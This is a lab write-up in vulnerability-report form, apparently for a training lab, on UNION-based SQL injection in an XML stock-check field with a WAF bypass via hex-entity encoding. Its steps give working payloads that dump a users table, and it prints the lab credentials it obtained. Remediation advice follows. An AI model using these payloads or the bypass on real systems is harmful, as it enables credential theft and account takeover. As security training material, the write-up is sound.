# UNION-Based SQL Injection with WAF Filter Bypass via XML Hex Entity Encoding in `POST /product/stock`

## Summary
A UNION-based SQL injection vulnerability exists in the `<storeId>` XML element of the stock-checking endpoint (`POST /product/stock`). Although a Web Application Firewall (WAF) inspects raw request bodies and blocks plain-text SQL keywords (`HTTP/2 403 Forbidden` with `"Attack detected"`), the WAF fails to decode XML character entities prior to inspection. By encoding the SQL payload into hexadecimal XML character entities (`&#x...;`) using Burp Suite's **Hackvertor** extension, an attacker bypasses the WAF filter completely; the backend XML parser automatically decodes the entities back into executable SQL before concatenating `<storeId>` into a PostgreSQL query, exposing all application user credentials (`administrator~fo2gmtshvlie3ezqemlg`).

* **Vulnerability Class:** SQL Injection (UNION-Based with WAF Bypass via XML Entity Encoding)
* **CWE:** CWE-89 (Improper Neutralization of Special Elements used in an SQL Command)
* **OWASP Top 10:** A03:2021 – Injection
* **Affected Endpoint:** `POST /product/stock` (`Content-Type: application/xml`)
* **Affected Parameter:** `<storeId>` XML element
* **Bypass Technique:** Hexadecimal XML Character Entity Encoding (`<@hex_entities>`)
* **Extracted Credentials:** `administrator : fo2gmtshvlie3ezqemlg`

---

## Steps to Reproduce

1. **Intercept `POST /product/stock` and Confirm WAF Keyword Filtering:**
   Capture the stock-check request in Burp Proxy, send it to **Repeater**, and inject a plain-text `UNION` probe inside `<storeId>`:

   ```xml
   <?xml version="1.0" encoding="UTF-8"?>
   <stockCheck>
       <productId>1</productId>
       <storeId>1 UNION select NULL</storeId>
   </stockCheck>

The WAF immediately blocks the request with HTTP/2 403 Forbidden and "Attack detected".


1. Bypass the WAF via XML Hex Entity Encoding & Determine Column Count:
Install the Hackvertor extension from the Burp BApp Store and wrap the payload inside <@hex_entities>...</@hex_entities> so Burp automatically encodes every character into XML hex entities (&#x...;) upon transmission:
```
<?xml version="1.0" encoding="UTF-8"?>
<stockCheck>
    <productId>1</productId>
    <storeId><@hex_entities>1 UNION SELECT NULL<@/hex_entities></storeId>
</stockCheck>
```
The encoded payload bypasses the WAF (HTTP/2 200 OK), and the backend XML parser decodes it into 1 UNION SELECT NULL, returning 799 units alongside null and confirming 1 visible text column.


2. Extract User Credentials from the users Table:
Because only one column is returned, concatenate username and password using PostgreSQL's || operator and a ~ delimiter inside <@hex_entities>:
```
<?xml version="1.0" encoding="UTF-8"?>
<stockCheck>
    <productId>1</productId>
    <storeId><@hex_entities>1 UNION SELECT username || '~' || password FROM users<@/hex_entities></storeId>
</stockCheck>
```
The server responds with HTTP/2 200 OK and dumps the entire users table directly in the response body:

| administrator~fo2gmtshvlie3ezqemlg

| wiener~caskw98qx8bewi7jvcnp

| carlos~zl8cgpla2a2bbaqmkjps


3. Authenticate as administrator:
Navigate to /login and sign in with administrator and fo2gmtshvlie3ezqemlg to achieve full administrative account takeover and solve the lab.


## Expected vs. Actual Behavior
| Expected Behavior: The backend application should validate <storeId> as a strict integer after XML parsing and bind it using a parameterized SQL query rather than relying solely on perimeter WAF string matching.

| Actual Behavior: Perimeter WAF signature checks are bypassed using standard XML hex character entities (&#x...;), and the decoded XML value is concatenated directly into a backend SQL query, returning sensitive database records in plain text.

## Proof of Concept (Screenshots)
1. WAF Blocking Plain-Text UNION SELECT (403 Forbidden)
![WAF Attack Detected Block](../screenshots/sqli-18-waf-blocked.png)
2. Bypassing the WAF with Hackvertor hex_entities (1 Column Confirmed)
![Hackvertor XML Entity Bypass and Column Count](../screenshots/sqli-18-hackvertor-union-null.png)
3. Extracting administrator Credentials (fo2gmtshvlie3ezqemlg)
![Extracted Administrator Credentials](../screenshots/sqli-18-credentials-extracted.png)
4. Lab 18 Solved (Authenticated as administrator)
![Lab 18 Solved](../screenshots/sqli-18-solved.png)


## Impact
An unauthenticated remote attacker can bypass perimeter WAF protections via standard XML character entity encoding and extract arbitrary database tables—including administrative credentials, password hashes, and customer PII—leading to complete administrative takeover of the application.

## Remediation
Use Parameterized Queries (Prepared Statements): Always bind parsed XML element values as typed parameters in SQL queries rather than concatenating decoded strings into SQL statements.

Enforce Strict Input Type Validation Post-Parsing: Validate that <productId> and <storeId> parse strictly as positive integers after XML deserialization and before database interaction.

Normalize Input Before WAF Inspection: Configure WAF rules to canonicalize and decode XML character entities prior to evaluating SQL injection signatures (defense-in-depth).
